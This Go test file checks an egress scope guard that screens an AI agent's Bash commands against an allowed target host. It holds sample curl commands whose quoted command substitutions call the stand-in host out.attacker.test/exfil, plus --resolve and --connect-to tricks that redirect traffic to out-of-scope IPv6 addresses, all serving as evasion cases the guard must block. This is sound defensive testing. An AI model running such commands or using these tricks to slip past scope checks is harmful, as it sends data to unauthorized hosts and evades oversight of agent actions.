package guard

import (
	"context"
	"encoding/json"
	"strings"
	"testing"

	"obsidra-sdk/hook"
	"obsidra/runctx"
)

func newBlockingScopeGuard() (*Guard, context.Context, func(string) bool) {
	g := New()
	g.SetScopeMode(ScopeModeBlock)
	g.SetScopeCheck(func(_ int64, host string) (bool, bool, error) { return host == "in.target.io", true, nil })
	ctx := runctx.With(context.Background(), runctx.Info{TaskID: 1})
	blocked := func(cmd string) bool {
		ev := hook.Event{ToolName: "Bash", Input: json.RawMessage(`{"command":` + strconvQuote(cmd) + `}`)}
		_, b := g.enforceScope(ctx, ev, cmd)
		return b
	}
	return g, ctx, blocked
}

// A command substitution inside a quoted curl payload/header value is executed
// by the shell before curl runs. Stripping the payload value wholesale used to
// drop the substitution's destination from the egress scan, so a nested curl
// to an out-of-scope host passed the gate.
func TestEgressScopeSeesCommandSubstitutionsInsidePayloadValues(t *testing.T) {
	_, _, blocked := newBlockingScopeGuard()
	outOfScope := []string{
		`curl -s https://in.target.io/api -d "$(curl -s https://out.attacker.test/exfil)"`,
		`curl -s https://in.target.io/api -H "X-Probe: $(curl -s https://out.attacker.test/exfil)"`,
		"curl -s https://in.target.io/api -d \"`curl -s https://out.attacker.test/exfil`\"",
		`curl -s https://in.target.io/api -d "$(printf x; curl -s https://out.attacker.test/exfil)"`,
		`curl -s https://in.target.io/api -d "$(curl -s https://out.attacker.test/$(echo nested))"`,
	}
	for _, cmd := range outOfScope {
		if !blocked(cmd) {
			t.Errorf("out-of-scope command substitution was allowed: %s", cmd)
		}
	}

	// Single-quoted substitution text is literal data, not executed by the
	// shell; it is the target's payload and must stay allowed.
	if blocked(`curl -s https://in.target.io/api -d '$(curl -s https://out.attacker.test/exfil)'`) {
		t.Error("single-quoted literal payload was blocked")
	}
	// A substitution whose destination is in scope stays allowed.
	if blocked(`curl -s https://in.target.io/api -d "$(curl -s https://in.target.io/ok)"`) {
		t.Error("in-scope command substitution was blocked")
	}

	// Direct helper contract: the substitution body is part of the egress text.
	text := bashEgressText(`curl -s https://in.target.io/api -d "$(curl -s https://out.attacker.test/exfil)"`)
	if !strings.Contains(text, "https://out.attacker.test/exfil") {
		t.Fatalf("bashEgressText dropped quoted substitution: %q", text)
	}
	literal := bashEgressText(`curl -s https://in.target.io/api -d '$(curl -s https://out.attacker.test/exfil)'`)
	if strings.Contains(literal, "out.attacker.test") {
		t.Fatalf("bashEgressText treated single-quoted text as executed: %q", literal)
	}
}

// --resolve/--connect-to addresses may be bracketed IPv6 literals. Splitting
// the spec on every ':' mangled them, so the dial target was never checked.
func TestEgressScopeParsesBracketedIPv6RedirectTargets(t *testing.T) {
	_, _, blocked := newBlockingScopeGuard()
	destinations := []string{
		`curl -s https://in.target.io/ --resolve in.target.io:443:[fd00::1]`,
		`curl -s https://in.target.io/ --resolve=in.target.io:443:[fd00::1]`,
		`curl -s https://in.target.io/ --resolve "in.target.io:443:[fd00::1]"`,
		`curl -s https://in.target.io/ --connect-to in.target.io:443:[fd00::1]:443`,
		`curl -s https://in.target.io/ --connect-to=in.target.io:443:[fd00::1]:443`,
		`curl -s https://in.target.io/ --connect-to "in.target.io:443:[fd00::1]:443"`,
	}
	for _, cmd := range destinations {
		if !blocked(cmd) {
			t.Errorf("bracketed IPv6 redirect destination was allowed: %s", cmd)
		}
	}

	targets := bashRedirectTargets(`curl -s https://in.target.io/ --resolve in.target.io:443:[fd00::1] --connect-to in.target.io:443:[fd00::2]:443`)
	joined := strings.Join(targets, " ")
	if !strings.Contains(joined, "http://[fd00::1]") || !strings.Contains(joined, "http://[fd00::2]") {
		t.Fatalf("redirect targets = %v, want both bracketed IPv6 hosts", targets)
	}
	// An in-scope redirect target must remain allowed.
	if blocked(`curl -s https://in.target.io/ --resolve in.target.io:443:in.target.io`) {
		t.Error("in-scope --resolve target was blocked")
	}
}
